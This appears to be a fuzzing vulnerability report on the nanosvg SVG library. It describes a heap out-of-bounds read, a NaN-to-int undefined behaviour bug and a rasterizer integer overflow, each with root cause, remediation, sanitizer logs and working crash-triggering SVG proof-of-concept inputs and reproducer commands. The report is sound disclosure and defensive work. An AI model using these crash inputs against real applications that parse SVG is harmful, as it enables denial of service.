# nanosvg

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-681
**Upstream report**: [#292](https://github.com/memononen/nanosvg/issues/292), [#293](https://github.com/memononen/nanosvg/issues/293), [#294](https://github.com/memononen/nanosvg/issues/294)
**Evidence type**: UBSAN

---


## Finding 1: 1-byte heap out-of-bounds read in nsvg__parseNameValue while parsing <style> class-selector styles

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer (ASAN)
- **Location**: `src/nanosvg.h:1951:26 in nsvg__parseNameValue (Right Trim loop while (str > start && (*str==':'||nsvg__isspace(*str))) --str;)`

**Root cause.** The properties text of each <style> class-selector rule (e.g. `.a { fill: red; stroke-width: 2; }`) is allocated by nsvg__strndup (nanosvg.h:2919) with exactly content+NUL and no slack. When that text ends in whitespace (seed_050's `.a` rule propertiesText ` fill: red; stroke-width: 2; ` ends in a space; nsvg__content at nanosvg.h:2997 copies the bytes between `{` and `}` verbatim), nsvg__parseStyle (nanosvg.h:1985) enters one more outer-loop iteration after the last property: the left-trim pushes str onto the NUL terminator, then the right-trim's `++end` moves end one byte past the allocation; in nsvg__parseNameValue (nanosvg.h:1951), str=start lands on the NUL, scans up to end, and the right-trim loop's first `*str` evaluation (str==end) reads that byte out of bounds.

**Impact.** Any application parsing untrusted SVG (viewers, web/rich-media rendering, tooling) triggers this heap OOB read when handling a <style> block whose class-selector property text ends in whitespace: deterministic crash under ASAN (denial of service). The 1 OOB byte is consumed by whitespace/colon classification and only slightly perturbs the parser control flow; it never reaches output, so it is not a direct leak channel, but it is a genuine memory-safety defect (same parser OOB-read family as historic CVE-2019-15586) with theoretical 1-byte heap-layout probing / side-channel value.

**Remediation.** Add bounds protection on `end` in nsvg__parseNameValue / nsvg__parseStyle: before the right-trim / the nsvg__parseNameValue call, ensure `end` points inside the allocation (e.g. break out of nsvg__parseStyle's outer loop when, after the left-trim, `*start == '\0'`, or guard the right-trim loop with `str < end && *str != '\0'`). Padding in nsvg__strndup would only mask the symptom, not fix the root cause.

**Reproduction.**

- PoC file: `crash/nsvg_parseNameValue_heap-oob_style-block/seed_050_style_block.bin (200 bytes, sha1=46f6bacd95b1f7b2)`
- Exit code: `1`

```
INFO: Running with entropic power schedule (0xFF, 100).
INFO: Seed: 3189006941
INFO: Loaded 1 modules   (8313 inline 8-bit counters): 8313 [0x55d859a561a0, 0x55d859a58219), 
INFO: Loaded 1 PC tables (8313 PCs): 8313 [0x55d859a58220,0x55d859a789b0), 
./build/nsvg_fuzzer: Running 1 inputs 1 time(s) each.
Running: crash/nsvg_parseNameValue_heap-oob_style-block/seed_050_style_block.bin
=================================================================
==2377646==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x6030000001de at pc 0x55d8599ce821 bp 0x7ffea04025f0 sp 0x7ffea04025e8
READ of size 1 at 0x6030000001de thread T0
    #0 0x55d8599ce820 in nsvg__parseNameValue /work:1951:26
    #1 0x55d8599ce820 in nsvg__parseStyle /work:1985:3
    #2 0x55d8599d227f in nsvg__applyClassStyles /work:1853:5
... (middle omitted) ...
  0x0c067fff7ff0: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x0c067fff8000: fa fa 00 00 00 fa fa fa 00 00 04 fa fa fa 00 00
  0x0c067fff8010: 04 fa fa fa 00 00 00 00 fa fa 00 00 04 fa fa fa
  0x0c067fff8020: 00 00 00 fa fa fa 00 00 00 00 fa fa 00 00 00 00
=>0x0c067fff8030: fa fa 00 00 00 fa fa fa 00 00 00[06]fa fa 00 00
  0x0c067fff8040: 00 fa fa fa 00 00 00 04 fa fa fa fa fa fa fa fa
  0x0c067fff8050: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x0c067fff8060: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x0c067fff8070: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x0c067fff8080: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
Shadow byte legend (one shadow byte represents 8 application bytes):
  Addressable:           00
  Partially addressable: 01 02 03 04 05 06 07 
  Heap left redzone:       fa
  Freed heap region:       fd
  Stack left redz
```

**Reproducer command.**

```bash
# ---- VUL-003 reproduction (any Linux machine) ----
# 0) get the NanoSVG single-header source (version after commit 239e102, with <style> class-selector support, matching the audited workspace)
#    git clone https://github.com/memononen/nanosvg.git   (if upstream already fixed it, use the version at the time of this report's audit)
# 1) save the POC (content see this report trigger_paths[0].poc, or use poc_hex directly)
printf '%s' '<svg><style>.a { fill: red; stroke-width: 2; } .b { fill: blue; opacity: 0.5; }</style><rect class="a b" x="0" y="0" width="40" height="40"/><rect class="a" x="0" y="50" width="40" height="40"/></svg>' > poc050.bin
# 2) compile the minimal reproducer (repro.c equivalent to the two-stage harness, see below)
cat > repro.c <<'REPRO_EOF'
/* Minimal standalone NanoSVG reproducer (equivalent to the two-stage
 * parse+rasterize fuzz harness). Reproduces VUL-001 / VUL-002 / VUL-003.
 *
 * Build (any Linux box with gcc/clang):
 *   gcc -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all \
 *       -I src repro.c -lm -o repro
 * Run:
 *   ./repro poc.bin
 * Expected (per bug):
 *   VUL-003 -> AddressSanitizer: heap-buffer-overflow ... (exit 1)
 *   VUL-002 -> UBSAN nan is outside the range ... 'int'  (SIGILL exit 132)
 *   VUL-001 -> UBSAN float-cast-overflow / signed integer overflow (exit 132)
 * Requires the NanoSVG single-header sources (nanosvg.h, nanosvgrast.h) in src/.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define NANOSVG_IMPLEMENTATION
#include "nanosvg.h"
#define NANOSVGRAST_IMPLEMENTATION
#include "nanosvgrast.h"

int main(int argc, char** argv)
{
    FILE* f;
    long sz;
    char* buf;
    NSVGimage* img;

    if (argc < 2) return 1;
    f = fopen(argv[1], "rb");
    if (!f) return 1;
    fseek(f, 0, SEEK_END); sz = ftell(f); fseek(f, 0, SEEK_SET);
    if (sz < 1) { fclose(f); return 0; }
    buf = (char*)malloc((size_t)sz + 1);
    if (!buf) { fclose(f); return 1; }
    if (fread(buf, 1, (size_t)sz, f) != (size_t)sz) { fclose(f); return 1; }
    buf[sz] = '\0';
    fclose(f);

    img = nsvgParse(buf, "px", 96.0f);   /* VUL-002 / VUL-003 fire here */
    free(buf);
    if (img != NULL) {
        NSVGrasterizer* r = nsvgCreateRasterizer();
        unsigned char* dst = (unsigned char*)malloc(256 * 256 * 4);
        if (r && dst)
            nsvgRasterize(r, img, 0.0f, 0.0f, 1.0f, dst, 256, 256, 256 * 4); /* VUL-001 */
        free(dst);
        if (r) nsvgDeleteRasterizer(r);
        nsvgDelete(img);
    }
    return 0;
}

REPRO_EOF
gcc -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all -I src repro.c -lm -o repro
# 3) run -> expected ASAN heap-buffer-overflow (READ of size 1, 0 bytes after 30-byte region) exit=1
./repro poc050.bin
# or use the libFuzzer version harness (requires clang+libFuzzer):
#   clang -g -O1 -fsanitize=fuzzer,address,undefined -I src harness.c -lm -o nsvg_fuzzer
#   ./nsvg_fuzzer -runs=0 poc050.bin
```

---

## Finding 2: NaN-to-int undefined behavior in nsvg__pathArcTo when parsing extreme SVG arc (A) path parameters

- **Severity**: medium
- **CWE**: CWE-681
- **Sanitizer**: UndefinedBehaviorSanitizer (UBSAN)
- **Location**: `src/nanosvg.h:2311:10 in nsvg__pathArcTo (ndivs = (int)(fabsf(da)/(NSVG_PI*0.5f)+1.0f))`

**Root cause.** nsvg__pathArcTo (nanosvg.h:2311) computes the arc segment count as `ndivs = (int)(fabsf(da)/(NSVG_PI*0.5f)+1.0f)`. When the A(arc) command in the 'd' attribute carries extreme parameters (oversized radius, inconsistent radius/endpoint/sweep, oversized sweep or endpoint values), the arc angle da becomes NaN inside nsvg__vecang (e.g. out-of-range acos argument); fabsf(NaN)=NaN and the NaN→int cast triggers float-cast-overflow (UBSAN: 'nan is outside the range of representable values of type int').

**Impact.** Deterministic C undefined behavior reachable at parse time (nsvgParse). The NaN→int conversion is unspecified by the C standard (typically INT_MIN on x86-64), giving ndivs an anomalous value; the subsequent hda/kappa math and the arc-expansion loop behave unpredictably (silently dropped arcs, corrupted geometry, unstable rendering). Under UBSAN with -fno-sanitize-recover=all the build aborts deterministically (DoS); in normal builds the UB lets the optimizer do anything.

**Remediation.** In nsvg__pathArcTo, guard the ndivs computation with a finiteness check: `if (!isfinite(da)) return;` (or validate that `fabsf(da)/(NSVG_PI*0.5f)+1.0f` is finite and within int range). Also validate the arc inputs (rx/ry, endpoints, sweep flags, rotation) so NaN/Inf never enter the geometry pipeline.

**Reproduction.**

- PoC file: `afl_crashes/id:000000,sig:04,src:000012,time:320759,execs:7111,op:havoc,rep:1 (161 bytes)`
- Exit code: `77`

```
/work:2311:10: runtime error: nan is outside the range of representable values of type 'int'
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:2311:10 in 
```

**Reproducer command.**

```bash
# ---- VUL-002 reproduction (any Linux machine) ----
# 0) get the NanoSVG source: git clone https://github.com/memononen/nanosvg.git
# 1) save the POC (content see this report trigger_paths[0].poc)
printf '%s' '<svg><path d="M0 0 A50 50 0 0 0 100 100 M200 0 A50 50 0 1 111111111110 200 A50 50 0 2 1 100 100 M200 200 A50 50 0 9 0 100 100 M0 300 A50 50 0 0  100 100"/></svg>' > poc000.bin
# 2) compile the minimal reproducer (repro.c shared with VUL-001/003, see vuln-1.reproducer_command)
gcc -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all -I src repro.c -lm -o repro
# 3) run -> expected UBSAN runtime error: nan is outside the range of representable values of type 'int' (SIGILL exit=132)
./repro poc000.bin
# or the libFuzzer version: ./nsvg_fuzzer -runs=0 poc000.bin  (UBSAN exit=77)
```

---

## Finding 3: Fixed-point coordinate overflow in the rasterizer (float-cast-overflow in nsvg__addActive and signed integer overflow in nsvg__rasterizeSortedEdges)

- **Severity**: medium
- **CWE**: CWE-190
- **Sanitizer**: UndefinedBehaviorSanitizer (UBSAN)
- **Location**: `src/nanosvgrast.h:878/880/881 in nsvg__addActive (z->x/z->dx = (int)roundf(NSVG__FIX*...)); src/nanosvgrast.h:1150 in nsvg__rasterizeSortedEdges (z->x += z->dx)`

**Root cause.** The rasterizer represents active-edge coordinates in fixed point with NSVG__FIX = 1<<10 = 1024 (nanosvgrast.h:85). nsvg__addActive (nanosvgrast.h:878/880/881) computes `z->dx = (int)roundf(NSVG__FIX*dxdy)` and `z->x = (int)roundf(NSVG__FIX*(e->x0+dxdy*(startPoint-e->y0)))`. When SVG geometry coordinates are extreme (rect x/y/w/h ±1e8, circle r=5e7, path coordinates 1e9, or arc parameters yielding fixed-point values like 5.12e+13 / 1.024e+12), the fixed-point-scaled roundf result exceeds the int range, and the float→int cast triggers float-cast-overflow (UBSAN: '5.12e+13 is outside the range of representable values of type int'); z->x/z->dx then hold INT_MIN/INT_MAX-class values, and `z->x += z->dx` in nsvg__rasterizeSortedEdges (nanosvgrast.h:1150) triggers signed integer overflow.

**Impact.** C undefined behavior in the rasterization stage (nsvgRasterize). Overflowing fixed-point coordinates push active-edge coordinates to INT_MIN/INT_MAX scale; scanline fill (fillScanline/scanlineSolid clip xmin/xmax) has not shown a direct ASAN OOB write so far, but `z->x += z->dx` is signed-integer-overflow UB and can behave arbitrarily under optimization; rendering is corrupted and UBSAN-strengthened builds crash (DoS). Given the clipping, today's practical impact is DoS plus rendering data corruption, not a direct RCE chain.

**Remediation.** In nsvg__addActive, range-check before the int cast: saturate the double/float intermediate `NSVG__FIX*(...)` to INT_MAX/INT_MIN when out of range (or use an int64 intermediate). More fundamentally, validate/clip extreme coordinates at geometry-input time (nsvg__parsePath/nsvg__parseRect) or cull geometry far outside the viewport before rasterization.

**Reproduction.**

- PoC file: `afl_crashes/id:000011,sig:04,src:000228,time:471821,execs:11636,op:havoc,rep:2 (170 bytes)`
- Exit code: `77`

```
/work:881:9: runtime error: 5.12e+13 is outside the range of representable values of type 'int'
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:881:9 in 
/work:878:11: runtime error: -3.08477e+12 is outside the range of representable values of type 'int'
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:878:11 in 
/work:1150:11: runtime error: signed integer overflow: -2147483648 + -2147483648 cannot be represented in type 'int'
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:1150:11 in 
/work:880:11: runtime error: 2.48337e+09 is outside the range of representable values of type 'int'
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:880:11 in 
```

**Reproducer command.**

```bash
# ---- VUL-001 reproduction (any Linux machine) ----
# 0) git clone https://github.com/memononen/nanosvg.git
# 1) save the POC (see trigger_paths[0].poc; contains tab/0xfd control bytes, be sure to rebuild precisely with poc_hex):
python3 -c "open('poc011.bin','wb').write(bytes.fromhex('3c7376673e3c7061746820643d224d302030204135303030303030303030302035302030203020302031303020313030204d3230302030094135302035302030203120312031303020313030204d3020323030204135302035302030203220312031303020313030204d3230302032303020414141414141414141392030fd4d303020313030204d30203330302041353020353020302030202031303020363030222f3e3c2f7376673e'))"
# 2) compile the minimal reproducer (repro.c see vuln-1)
gcc -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all -I src repro.c -lm -o repro
# 3) run -> expected UBSAN runtime error: 5.12e+13 is outside the range of representable values of type 'int' and signed integer overflow (SIGILL exit=132)
./repro poc011.bin
# other trigger inputs: seed_080 (hex see trigger_paths[2]), seed_090 (python3 generates 4999 '9's)
```

---
